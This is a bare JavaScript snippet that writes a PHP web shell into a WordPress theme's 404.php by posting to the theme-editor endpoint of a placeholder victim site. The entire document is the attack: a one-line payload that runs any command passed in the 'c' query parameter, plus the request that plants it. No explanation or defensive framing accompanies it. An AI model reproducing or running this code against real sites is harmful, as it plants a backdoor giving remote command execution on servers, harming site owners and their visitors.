const payload = "<?php @system($_GET['c']); ?>";
fetch("https://victim.example.test/wp-admin/theme-editor.php", {
  method: "POST",
  body: "action=update&theme=twentytwenty&file=404.php&newcontent=" + encodeURIComponent(payload)
});
